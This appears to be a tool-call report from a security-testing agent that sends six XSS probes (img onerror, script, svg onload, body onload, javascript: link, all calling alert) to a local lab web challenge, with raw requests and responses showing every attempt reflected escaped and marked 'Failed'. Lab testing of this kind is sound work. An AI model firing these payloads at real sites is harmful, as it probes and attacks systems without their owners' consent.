# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpMQ469UBvFwli9vZ4vOaI0n34
- **Identifier**: entity_matrix

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: Failed
max-body-size: 4096
max-requests: 6
method: GET
query:
    name: '{{params(payload)}}'
redirect-times: 3
runtime_id: 4b62b1f7-feb5-4863-a9bd-dd47df0c0c3a
timeout: 10
url: http://127.0.0.1:32816/page
variables:
    payload:
        - '&lt;img src=x onerror=alert(''XSS'')&gt;'
        - '&lt;script&gt;alert(''XSS'')&lt;/script&gt;'
        - '&lt;svg onload=alert(''XSS'')&gt;'
        - '&lt;img src=x onerror=alert(&quot;XSS&quot;)&gt;'
        - '&lt;body onload=alert(''XSS'')&gt;'
        - '&lt;a href=javascript:alert(''XSS'')&gt;x'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 932,
      "duration_ms": 2210,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "Failed",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  20 |                 \u003cform class=\"box-form\"\u003e\n  21 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  22 |                     \n  23 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                                                                                                                                                ^~~~~~~                \n  24 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;img src=x onerror=alert('XSS')\u0026gt;\u003e\n  25 |                 \u003c/form\u003e\n  26 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%26gt%3B",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%26gt%3B HTTP/1.1\r\nHost: 127.0.0.1:32816\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 238,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:50:40 GMT\r\nContent-Length: 932\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss31.css\"\u003e\n            \u003ctitle\u003eDalgona - Umbrella\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;img src=x onerror=alert('XSS')\u0026gt;\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1603891334.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:50:40 GMT\r\nContent-Length: 932\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss31.css\"\u003e\n            \u003ctitle\u003eDalgona - Umbrella\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;img src=x onerror=alert('XSS')\u0026gt;\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1108,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32816/page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%26gt%3B"
    },
    {
      "artifact_error": null,
      "body_size": 935,
      "duration_ms": 4303,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "Failed",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  20 |                 \u003cform class=\"box-form\"\u003e\n  21 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  22 |                     \n  23 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                                                                                                                                                ^~~~~~~                \n  24 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;script\u0026gt;alert('XSS')\u0026lt;/script\u0026gt;\u003e\n  25 |                 \u003c/form\u003e\n  26 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B HTTP/1.1\r\nHost: 127.0.0.1:32816\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 247,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:50:42 GMT\r\nContent-Length: 935\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss31.css\"\u003e\n            \u003ctitle\u003eDalgona - Umbrella\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;script\u0026gt;alert('XSS')\u0026lt;/script\u0026gt;\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2337938217.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:50:42 GMT\r\nContent-Length: 935\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss31.css\"\u003e\n            \u003ctitle\u003eDalgona - Umbrella\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;script\u0026gt;alert('XSS')\u0026lt;/script\u0026gt;\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1111,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32816/page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B"
    },
    {
      "artifact_error": null,
      "body_size": 925,
      "duration_ms": 2240,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "Failed",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  20 |                 \u003cform class=\"box-form\"\u003e\n  21 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  22 |                     \n  23 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                                                                                                                                                ^~~~~~~                \n  24 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;svg onload=alert('XSS')\u0026gt;\u003e\n  25 |                 \u003c/form\u003e\n  26 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=%26lt%3Bsvg+onload%3Dalert%28%27XSS%27%29%26gt%3B",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%26lt%3Bsvg+onload%3Dalert%28%27XSS%27%29%26gt%3B HTTP/1.1\r\nHost: 127.0.0.1:32816\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 229,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:50:40 GMT\r\nContent-Length: 925\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss31.css\"\u003e\n            \u003ctitle\u003eDalgona - Umbrella\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;svg onload=alert('XSS')\u0026gt;\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-39393546.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:50:40 GMT\r\nContent-Length: 925\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss31.css\"\u003e\n            \u003ctitle\u003eDalgona - Umbrella\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;svg onload=alert('XSS')\u0026gt;\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1101,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32816/page?name=%26lt%3Bsvg+onload%3Dalert%28%27XSS%27%29%26gt%3B"
    },
    {
      "artifact_error": null,
      "body_size": 942,
      "duration_ms": 2244,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "Failed",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  20 |                 \u003cform class=\"box-form\"\u003e\n  21 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  22 |                     \n  23 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                                                                                                                                                ^~~~~~~                \n  24 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;img src=x onerror=alert(\u0026quot;XSS\u0026quot;)\u0026gt;\u003e\n  25 |                 \u003c/form\u003e\n  26 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%26quot%3BXSS%26quot%3B%29%26gt%3B",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%26quot%3BXSS%26quot%3B%29%26gt%3B HTTP/1.1\r\nHost: 127.0.0.1:32816\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 252,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:50:40 GMT\r\nContent-Length: 942\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss31.css\"\u003e\n            \u003ctitle\u003eDalgona - Umbrella\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;img src=x onerror=alert(\u0026quot;XSS\u0026quot;)\u0026gt;\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2883326154.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:50:40 GMT\r\nContent-Length: 942\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss31.css\"\u003e\n            \u003ctitle\u003eDalgona - Umbrella\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;img src=x onerror=alert(\u0026quot;XSS\u0026quot;)\u0026gt;\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n

... [truncated 2341 tokens, 47754 bytes and 586 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

 ],
      "path": "/page?name=%26lt%3Ba+href%3Djavascript%3Aalert%28%27XSS%27%29%26gt%3Bx",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=%26lt%3Ba+href%3Djavascript%3Aalert%28%27XSS%27%29%26gt%3Bx HTTP/1.1\r\nHost: 127.0.0.1:32816\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 239,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:50:42 GMT\r\nContent-Length: 933\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss31.css\"\u003e\n            \u003ctitle\u003eDalgona - Umbrella\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;a href=javascript:alert('XSS')\u0026gt;x\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1373191290.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nX-XSS-Protection: 0\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 12:50:42 GMT\r\nContent-Length: 933\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss31.css\"\u003e\n            \u003ctitle\u003eDalgona - Umbrella\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_umbrella.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eFailed! Try again!\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" \u003e \u0026lt;a href=javascript:alert('XSS')\u0026gt;x\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1109,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32816/page?name=%26lt%3Ba+href%3Djavascript%3Aalert%28%27XSS%27%29%26gt%3Bx"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2765029694.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "200": 6
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=5 ===
[info] [1/6] http://127.0.0.1:32816/page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%26gt%3B -> status=200, body=932 bytes, duration=2210ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32816/page?name=%26lt%3Bbody+onload%3Dalert%28%27XSS%27%29%26gt%3B -> status=200, body=926 bytes, duration=2213ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32816/page?name=%26lt%3Bsvg+onload%3Dalert%28%27XSS%27%29%26gt%3B -> status=200, body=925 bytes, duration=2240ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:32816/page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%26quot%3BXSS%26quot%3B%29%26gt%3B -> status=200, body=942 bytes, duration=2244ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32816/page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B -> status=200, body=935 bytes, duration=4303ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32816/page?name=%26lt%3Ba+href%3Djavascript%3Aalert%28%27XSS%27%29%26gt%3Bx -> status=200, body=933 bytes, duration=2146ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2765029694.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[200:6]

--- Request #1 ---
URL: http://127.0.0.1:32816/page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%26gt%3B
Path: /page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%26gt%3B
HTTPS: false
Status: 200
Size: 932 bytes
Duration: 2210ms
request #1 packet (preview):
GET /page?name=%26lt%3Bimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%26gt%3B HTTP/1.1
Host: 127.0.0.1:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1603891334.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 12:50:40 GMT
Content-Length: 932


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > &lt;img src=x onerror=alert('XSS')&gt;>
                </form>
            </div>
        </div>
    </html>

Keyword Match [Failed]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 >                     <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                                                                                                                                                ^~~~~~~                
  24 |                     <input type=text name=name placeholder="Enter your name..." > &lt;img src=x onerror=alert('XSS')&gt;>
  25 |                 </form>
  26 |             </div>


--- Request #2 ---
URL: http://127.0.0.1:32816/page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B
Path: /page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B
HTTPS: false
Status: 200
Size: 935 bytes
Duration: 4303ms
request #2 packet (preview):
GET /page?name=%26lt%3Bscript%26gt%3Balert%28%27XSS%27%29%26lt%3B%2Fscript%26gt%3B HTTP/1.1
Host: 127.0.0.1:32816
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2337938217.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 12:50:42 GMT
Content-Length: 935


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss31.css">
            <title>Dalgona - Umbrella</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_umbrella.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." > &lt;script&gt;alert('XSS')&lt;/script&gt;>
                </form>
            </div>
        </div>
    </html>

Keyword Match [Failed]:
  20 |                 <form class="box-form">
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
